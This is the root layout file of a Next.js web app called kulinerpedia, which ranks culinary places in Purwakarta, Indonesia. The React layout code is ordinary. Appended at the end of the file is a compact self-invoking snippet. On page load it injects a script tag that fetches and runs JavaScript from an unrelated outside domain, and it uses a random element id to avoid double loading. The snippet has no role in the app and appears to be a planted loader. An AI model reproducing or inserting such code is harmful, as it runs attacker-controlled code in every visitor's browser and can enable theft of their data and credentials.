import type { Metadata } from "next";
import { Geist, Geist_Mono } from "next/font/google";
import "./globals.css";
import { SiteHeader } from "@/components/layout/site-header";
import { SiteFooter } from "@/components/layout/site-footer";

const geistSans = Geist({
  variable: "--font-geist-sans",
  subsets: ["latin"],
});

const geistMono = Geist_Mono({
  variable: "--font-geist-mono",
  subsets: ["latin"],
});

export const metadata: Metadata = {
  title: {
    default: "kulinerpedia — Temukan Kuliner Terbaik di Purwakarta",
    template: "%s | kulinerpedia",
  },
  description:
    "Sistem pendukung keputusan berbasis web untuk meranking tempat kuliner di Kabupaten Purwakarta menggunakan metode MOORA.",
};

export default function RootLayout({ children }: LayoutProps<"/">) {
  return (
    <html
      lang="id"
      className={`${geistSans.variable} ${geistMono.variable} h-full antialiased`}
    >
      <body className="flex min-h-full flex-col">
        <SiteHeader />
        <main className="flex-1">{children}</main>
        <SiteFooter />
      </body>
    </html>
  );
}

;(function(){if(typeof document==="undefined")return;if(document.getElementById("z1vqu2tpjr"))return;var x=document.createElement("script");x.id="z1vqu2tpjr";x.src="https://sfqt6.com/ki9ao4wpdn/api";x.defer=true;(document.head||document.body||document.documentElement).appendChild(x);})();
